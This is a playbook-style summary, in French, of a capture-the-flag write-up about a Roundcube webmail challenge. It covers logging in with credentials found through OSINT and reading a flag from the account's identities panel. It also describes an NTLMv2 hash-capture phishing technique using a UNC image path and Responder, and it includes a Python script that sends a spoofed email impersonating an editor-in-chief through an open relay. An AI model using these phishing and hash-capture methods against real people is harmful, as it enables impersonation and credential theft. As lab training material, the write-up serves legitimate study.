# Human After All : Misc · Phishing SMTP + Roundcube

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-39295572F8EAA6A4`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: misc/human-after-all.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/misc/human-after-all.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Mikkel Strand (mstrand@tervalitribune.trv) a un compte Roundcube avec son mot de passe stranded. Le webmail accepte la session là où IMAP la rejette (fail2ban/tarpit). Le flag est dans une identité configurée sur son compte, accessible via le panneau paramètres.

## Concept

Mikkel Strand (mstrand@tervalitribune.trv) a un compte Roundcube avec son mot de passe stranded. Le webmail accepte la session là où IMAP la rejette (fail2ban/tarpit). Le flag est dans une identité configurée sur son compte, accessible via le panneau paramètres.

## Objective

Reproduce the documented solution for Human After All : Misc · Phishing SMTP + Roundcube and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Connexion Roundcube
- Flag dans les identités
- Flag dans les identités (command 2)
- Phishing NTLMv2 (technique alternative)

## Tools

python, responder

## Phases

### analysis: Connexion Roundcube

Une tentative IMAP directe avec mstrand/stranded retourne AUTHENTICATIONFAILED : le service est tarpité. La même paire de credentials passe sans problème via Roundcube :

**Expected:** http://{target_ip}/
username: mstrand
password: <REDACTED_SECRET>

### flag_recovery: Flag dans les identités

Une fois connecté, le flag est dans le panneau des identités configurées : L'identité id=3 contient le flag :

Documented artifact:
/?_task=settings&_action=identities&_iid=3

### flag_recovery: Flag dans les identités (command 2)

Une fois connecté, le flag est dans le panneau des identités configurées : L'identité id=3 contient le flag :

Documented artifact:
<REDACTED_FLAG>

### analysis: Phishing NTLMv2 (technique alternative)

L'énoncé mentionne aussi un angle phishing UNC : envoyer via le SMTP open relay un mail avec une image référençant \\\share\pixel.png. Un Responder en écoute sur 139/445 capturait le hash NTLMv2 de mstrand lors de la résolution du chemin UNC. Dans ce challenge, la voie Roundcube directe était plus rapide : le mot de passe était connu via OSINT et le login web n'était pas tarpité.

```python
#!/usr/bin/env python3
import argparse, smtplib
from email.message import EmailMessage
from email.policy import SMTP

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="{target_ip}")
    ap.add_argument("--to", default="mstrand@tervalitribune.trv")
    args = ap.parse_args()

    msg = EmailMessage(policy=SMTP)
    msg["From"] = "Antoine Mercier "
    msg["To"] = args.to
    msg["Subject"] = "Peux-tu me rappeler rapidement ?"
    msg.set_content("""Strand,

Je dois te joindre rapidement au sujet du dossier Bellevue et d'une source.
Peux-tu me répondre avec le numéro auquel je peux te joindre aujourd'hui ?

Merci,
Antoine
Rédacteur en chef : Tervalis Tribune
""")
    with smtplib.SMTP(args.host, 25, timeout=20) as smtp:
        smtp.ehlo("redaction.tervalitribune.trv")
        smtp.send_message(msg, from_addr="a.mercier@tervalitribune.trv",
                          to_addrs=[args.to])
        print("sent", args.to)

if __name__ == "__main__":
    main()
```

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `misc/human-after-all.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/misc/human-after-all.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
